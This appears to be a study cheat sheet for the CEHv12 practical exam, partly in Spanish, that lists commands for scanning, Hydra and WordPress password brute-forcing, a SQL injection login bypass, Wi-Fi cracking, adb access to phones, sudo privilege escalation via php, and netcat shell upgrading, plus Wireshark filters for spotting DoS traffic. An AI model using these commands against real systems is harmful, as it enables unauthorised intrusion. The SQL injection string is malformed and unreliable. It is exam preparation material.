**### CEHv12 Practical:**

_**## SCANNING NETWORK:**_

# NMAP:

* `nmap -sn ip/mask` _ping scan for host discovery_
* `nmap -p- -sV ip` _service discovery all ports_
* 

# Brute force
* Hydra
** FTP: 

`hydra -l chris -P /usr/share/seclists/Passwords/probable-v2-top1575.txt ftp://10.10.65.160 -V`


# Web hacking:

## WordPress

- wpscan -url http://[ip]:[port]/[wp folder] -u usuario - P passlist.txt

- Metasploit auxiliary/scanner/http/wordpress_login_enum

## SQLi

- Auth bypass: admin'OR==1 –

# Codificación y Cryptografía

* De/Codificación: https://www.boxentriq.com/ (base64, Hex,...)

* PGP:

- Fichero encriptado .pgp con fichero .asc

Si tenemos estos dos ficheros el .asc contiene la clave privada

** Criptool (Windows)

** SNOW (Windows):
- SNOW.exe -C -p "password" textfile.txt




# Análisis código

* Java Script:
** http://www.jsnice.org/ (Pasa de código "feo" a "bonito")

** https://prettier.io/

** https://jsconsole.com/ (Ejecución de código)

** https://beautifytools.com/javascript-obfuscator.php# (Ofuscador JavaScript)


# Mobile Hacking:

1- nmap ip -sV -p 5555    (Scan for adb port)
2- adb connect IP:5555    (Connect adb with parrot)
3- adb shell              (Access mobile device on parrot)


# WIFI Hacking:

- WEB: aircrack-ng [pcap file]
- WPA2: aircrack-ng -a2 -b [BSSID] -w [passwordlist] [wpa2pcapfile]


# SMB
* MAN smbclient: https://www.samba.org/samba/docs/current/man-html/smbclient.1.html

# PRIVILEGE ESCALATION: Abusing Sudo

* Interesting link about this: https://gtfobins.github.io/

* If the binary is allowed to run as superuser by sudo, it does not drop the elevated privileges and may be used to access the file system, escalate or maintain privileged access.

`CMD="/bin/sh"`

`sudo php -r "system('$CMD');"`


## Upgrading TTY

Once we connect to a shell through Netcat, we will notice that we can only type commands or backspace, but we cannot move the text cursor left or right to edit our commands, nor can we go up and down to access the command history. To be able to do that, we will need to upgrade our TTY. This can be achieved by mapping our terminal TTY with the remote TTY.

There are multiple methods to do this. For our purposes, we will use the python/stty method. In our netcat shell, we will use the following command to use python to upgrade the type of our shell to a full TTY:

`eugeniolpa@htb[/htb]$ python -c 'import pty; pty.spawn("/bin/bash")'`

After we run this command, we will hit ctrl+z to background our shell and get back on our local terminal, and input the following stty command:

`www-data@remotehost$ ^Z`

`eugeniolpa@htb[/htb]$ stty raw -echo`

`eugeniolpa@htb[/htb]$ fg`

`[Enter]`

`[Enter]`

`www-data@remotehost$`

Once we hit fg, it will bring back our netcat shell to the foreground. At this point, the terminal will show a blank line. We can hit enter again to get back to our shell or input reset and hit enter to bring it back. At this point, we would have a fully working TTY shell with command history and everything else.

We may notice that our shell does not cover the entire terminal. To fix this, we need to figure out a few variables. We can open another terminal window on our system, maximize the windows or use any size we want, and then input the following commands to get our variables:

`eugeniolpa@htb[/htb]$ echo $TERM`

`xterm-256color`

`eugeniolpa@htb[/htb]$ stty size`

`67 318`

The first command showed us the TERM variable, and the second shows us the values for rows and columns, respectively. Now that we have our variables, we can go back to our netcat shell and use the following command to correct them:

`www-data@remotehost$ export TERM=xterm-256color`

`www-data@remotehost$ stty rows 67 columns 318`

Once we do that, we should have a netcat shell that uses the terminal's full features, just like an SSH connection.

## Wireshark

### Locate logins:

`http.request.method==POST`

### Locate machine causing DoS:

Go to Statistics --> IPv4 Statistics --> Source and Destination Addresses

Apply filter: `tcp.flags.syn==1 and tcp.flags.ack==0`

In source IPv4, locate IP with bigger count (have to be attacker machine), and in Destination IPv4 Addresses locate IP with most count (have to be victim machine)

### Locate machine causing DDoS:

Same as DoS, but in source there will be various machines with most packets count, and in destination there will be one machine with most packets count.